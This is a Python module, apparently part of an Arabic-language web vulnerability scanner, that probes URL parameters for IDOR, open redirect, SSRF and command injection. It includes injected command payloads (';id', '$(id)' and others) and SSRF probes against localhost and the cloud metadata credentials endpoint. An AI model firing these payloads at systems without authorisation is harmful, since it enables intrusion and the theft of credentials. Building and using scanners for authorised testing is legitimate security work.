# -*- coding: utf-8 -*-
import core as K
import re, urllib.parse

def _idor():
    K.head("IDOR — تغيير الأرقام")
    K.typeln("flipping numeric ids ...")
    n = 0
    for k, vals in K.PARAMS.items():
        for full, v in vals[:3]:
            if not str(v).isdigit(): continue
            sp = urllib.parse.urlsplit(full)
            bq = urllib.parse.parse_qs(sp.query)
            bodies = {}
            for x in (int(v)-1, int(v), int(v)+1):
                if x < 0: continue
                qs = dict(bq); qs[k] = [str(x)]
                u = urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, urllib.parse.urlencode(qs, doseq=True), ""))
                c, h, b, _ = K.fetch(u)
                if c is not None: bodies[x] = K.txt(b)
            if len(bodies) < 2: continue
            if len(set(bodies.values())) > 1:
                K.say("  ✔ تغيير %s في %s بيرجع محتوى مختلف" % (k, sp.path))
                K.hit("IDOR: تغيير %s بيعرض بيانات تانية في %s" % (k, sp.path), "medium", full,
                      "كل id بيرجع محتوى مختلف", "idor")
                n += 1; break
    if not n: K.miss("مفيش IDOR ظاهر")

def _redirect():
    K.head("Open Redirect")
    K.typeln("trying redirect payloads ...")
    keys = ("url","redirect","next","return","to","goto","dest","continue","target","r")
    probe = "https://example.com/kk-test"
    n = 0
    for k, vals in K.PARAMS.items():
        if k.lower() not in keys: continue
        for full, v in vals[:2]:
            sp = urllib.parse.urlsplit(full)
            qs = urllib.parse.parse_qs(sp.query); qs[k] = [probe]
            u = urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, urllib.parse.urlencode(qs, doseq=True), ""))
            c, h, b, final = K.fetch(u)
            if final and "example.com" in final:
                K.say("  ✔ بيحوّلك لأي مكان في %s" % k)
                K.hit("Open Redirect في %s (خانة %s)" % (sp.path, k), "medium", u,
                      "اتحوّل فعلاً لـ example.com", "redirect")
                n += 1; break
    if not n: K.miss("مفيش تحويل مفتوح")

def _ssrf():
    K.head("SSRF")
    K.typeln("trying ssrf payloads ...")
    keys = ("url","uri","link","src","image","img","fetch","load","file","host","proxy")
    probes = [("http://127.0.0.1:9/", ["refused","failed to connect"]),
              ("http://169.254.169.254/latest/meta-data/", ["ami-","instance-id","security-credentials"])]
    n = 0
    for k, vals in K.PARAMS.items():
        if k.lower() not in keys: continue
        for full, v in vals[:2]:
            sp = urllib.parse.urlsplit(full)
            for pr, signs in probes:
                qs = urllib.parse.parse_qs(sp.query); qs[k] = [pr]
                u = urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, urllib.parse.urlencode(qs, doseq=True), ""))
                c, h, b, _ = K.fetch(u, timeout=12)
                if c is None: continue
                t = K.txt(b).lower()
                if any(s in t for s in signs):
                    K.say("  ✔ السيرفر بيجيب لينكات من جوه (%s)" % k)
                    K.hit("SSRF في %s (خانة %s)" % (sp.path, k), "high", u,
                          "حاول يتصل بعنوان داخلي", "ssrf")
                    n += 1; break
            if n >= 3: return
    if not n: K.miss("مفيش SSRF")

CMDI = [";id", "|id", "&&id", "`id`", "$(id)"]

def _cmdinj():
    K.head("حقن أوامر")
    K.typeln("trying command injection ...")
    n = 0; done = set()
    for k, vals in K.PARAMS.items():
        for full, v in vals[:2]:
            sp = urllib.parse.urlsplit(full)
            if (sp.path, k) in done: continue
            for pl in CMDI:
                qs = urllib.parse.parse_qs(sp.query); qs[k] = [str(v) + pl]
                u = urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, urllib.parse.urlencode(qs, doseq=True), ""))
                c, h, b, _ = K.fetch(u)
                if c is None: continue
                t = K.txt(b)
                if "uid=" in t and "gid=" in t:
                    K.say("  ✔ السيرفر نفّذ أمر من خلال %s [%s]" % (sp.path, k))
                    K.hit("حقن أوامر في %s (خانة %s)" % (sp.path, k), "high", u,
                          "الرد فيه uid=/gid=", "cmdinj")
                    done.add((sp.path, k)); n += 1; break
    if not n: K.miss("مفيش تنفيذ أوامر")

def run():
    _idor(); _redirect(); _ssrf(); _cmdinj()
